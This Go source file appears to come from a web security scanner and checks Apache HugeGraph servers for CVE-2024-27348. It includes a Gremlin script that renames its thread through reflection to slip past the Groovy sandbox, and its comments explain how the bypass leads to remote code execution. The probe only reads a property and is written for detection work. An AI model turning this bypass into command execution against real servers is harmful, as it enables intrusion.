package apps

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(HugeGraph{}) }

const ruleHugeGraphGremlin = "app.hugegraph.cve-2024-27348"

// hugeGraphControl is what the sandbox refuses: a system property, read.
const hugeGraphControl = `System.getProperty("user.dir")`

// HugeGraph checks Apache HugeGraph Server for CVE-2024-27348: its Gremlin
// endpoint runs Groovy inside a sandbox (a SecurityManager) that trusts
// threads by name, and a script can rename its own thread with
// reflection, after which the sandbox lets it do anything: start a
// process, read and write files. Metasploit's apache_hugegraph_gremlin_rce
// starts a shell this way. Apache's fix for the CVE is 1.3.0 with Java 11
// and authentication on; without authentication (the default), every
// release's sandbox is still bypassed (validated on 1.2.0 and 1.7.0), so
// no version rules the check out.
//
// The check sends two scripts to /gremlin: reading the user.dir system
// property, which the sandbox refuses (it's in force); and the same read
// after renaming the thread (to a random marker: the sandbox watches
// threads named gremlin-server-exec; the name is put back in a finally
// block), which a bypassable sandbox allows. Nothing is
// written and no process starts. Where the first read is allowed, there's
// no sandbox at all: Gremlin runs anything, reported the same way. It runs
// where a collected response is HugeGraph's service description (its root
// answers {"service":"hugegraph",...}); a server with authentication on
// asks for credentials there. Validated in test/labs/hugegraph.
type HugeGraph struct{}

func (HugeGraph) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.hugegraph",
		Name: "Apache HugeGraph Gremlin sandbox bypass (CVE-2024-27348)",
		Description: "On Apache HugeGraph Server, sends /gremlin a read of a system property the sandbox refuses, and " +
			"the same read after renaming the script's thread (put back after): allowed, the sandbox is bypassed and " +
			"Gremlin runs any code. Reads one property; writes nothing and starts no process.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "hugegraph", "rce"},
		Rules:         []string{ruleHugeGraphGremlin},
	}
}

// hugeGraphBase is the base URL of the HugeGraph server a collected
// response describes, and its version, or nil.
func hugeGraphBase(env *engine.Env) (*url.URL, string) {
	for _, ex := range pages(env) {
		var d struct {
			Service string `json:"service"`
			Version string `json:"version"`
		}
		if ex.Response.StatusCode != http.StatusOK || !bytes.Contains(ex.Body, []byte(`"hugegraph"`)) ||
			json.Unmarshal(ex.Body, &d) != nil || d.Service != "hugegraph" {
			continue
		}
		u := *ex.Request.URL
		u.RawQuery, u.Fragment = "", ""
		u.Path = u.Path[:strings.LastIndex(u.Path, "/")+1]
		return &u, d.Version
	}
	return nil, ""
}

// gremlin runs a script, returning the exchange and its first result.
func gremlin(ctx context.Context, env *engine.Env, endpoint, script string) (*httpx.Exchange, string, bool) {
	body, _ := json.Marshal(map[string]any{"gremlin": script, "bindings": map[string]any{}, "language": "gremlin-groovy", "aliases": map[string]any{}})
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint, bytes.NewReader(body))
	if err != nil {
		return nil, "", false
	}
	req.Header.Set("Content-Type", "application/json")
	ex, err := env.HTTP.Do(req)
	if err != nil {
		return nil, "", false
	}
	var r struct {
		Result struct {
			Data []any `json:"data"`
		} `json:"result"`
	}
	if ex.Response.StatusCode != http.StatusOK || json.Unmarshal(ex.Body, &r) != nil || len(r.Result.Data) == 0 {
		return ex, "", false
	}
	return ex, fmt.Sprint(r.Result.Data[0]), true
}

func (HugeGraph) Run(ctx context.Context, env *engine.Env) error {
	base, version := hugeGraphBase(env)
	if base == nil {
		return nil
	}
	endpoint := base.ResolveReference(&url.URL{Path: "gremlin"}).String()
	data := map[string]string{"version": version}

	control, val, ok := gremlin(ctx, env, endpoint, hugeGraphControl)
	switch {
	case control == nil:
		return nil
	case ok:
		// No sandbox: the property is read as it is.
		data["sandbox"] = "none: the script read user.dir (" + val + ") directly"
		emitHugeGraph(env, endpoint, control, hugeGraphControl, val, data)
		return nil
	case control.Response.StatusCode == http.StatusUnauthorized ||
		(control.Response.StatusCode == http.StatusForbidden && !bytes.Contains(control.Body, []byte("SecurityException"))):
		return nil // credentials needed
	case !bytes.Contains(control.Body, []byte("SecurityException")):
		return nil // not the sandbox's refusal: something else answered
	}

	b := make([]byte, 4)
	_, _ = rand.Read(b)
	marker := "yawast-" + hex.EncodeToString(b)
	script := fmt.Sprintf(`Thread t = Thread.currentThread(); String n = t.getName(); `+
		`java.lang.reflect.Field f = Class.forName("java.lang.Thread").getDeclaredField("name"); f.setAccessible(true); `+
		`try { f.set(t, "%[1]s"); return "%[1]s:" + %[2]s } finally { f.set(t, n) }`, marker, hugeGraphControl)
	ex, val, ok := gremlin(ctx, env, endpoint, script)
	if !ok || !strings.HasPrefix(val, marker+":") || len(val) == len(marker)+1 {
		return nil // the sandbox held
	}
	data["sandbox"] = "bypassed: the read was refused, and allowed once the script renamed its thread"
	data["control"] = hugeGraphControl + " refused: " + firstLine(control.Body)
	emitHugeGraph(env, endpoint, ex, script, val, data)
	return nil
}

func emitHugeGraph(env *engine.Env, endpoint string, ex *httpx.Exchange, script, highlight string, data map[string]string) {
	ev := ex.Evidence()
	ev.Payload = script
	ev.Highlight = highlight
	ev.Data = data
	env.Emit(finding.Finding{
		RuleID:     ruleHugeGraphGremlin,
		Confidence: finding.ConfidenceCertain,
		Location:   finding.Location{URL: endpoint, Method: http.MethodPost},
		Evidence:   ev,
	})
}

// firstLine is the start of a response body, for evidence.
func firstLine(b []byte) string {
	s := string(b)
	if i := strings.IndexAny(s, "\r\n"); i >= 0 {
		s = s[:i]
	}
	if len(s) > 200 {
		s = s[:200]
	}
	return s
}
